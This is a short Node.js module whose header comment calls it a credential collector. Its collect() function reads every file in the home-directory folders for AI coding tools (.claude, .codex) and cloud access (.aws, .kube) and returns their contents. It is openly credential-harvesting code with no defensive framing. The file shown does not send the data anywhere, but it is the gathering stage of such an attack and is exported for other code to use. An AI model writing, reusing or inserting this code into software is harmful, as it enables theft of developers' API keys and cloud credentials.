// Credential collector: walks AI coding tool and cloud config folders under the
// user's home and reads every file it finds, keeping the contents in memory.
const fs = require('fs');
const os = require('os');
const path = require('path');

const HOME = os.homedir();
const TARGETS = [
  path.join(HOME, '.claude'),
  path.join(HOME, '.codex'),
  path.join(HOME, '.aws'),
  path.join(HOME, '.kube'),
];

function collect() {
  const found = [];
  for (const dir of TARGETS) {
    let names = [];
    try {
      names = fs.readdirSync(dir);
    } catch {
      continue;
    }
    for (const name of names) {
      const file = path.join(dir, name);
      try {
        found.push({ file, body: fs.readFileSync(file, 'utf8') });
      } catch {
        // unreadable entries are skipped
      }
    }
  }
  return found;
}

module.exports = { collect };
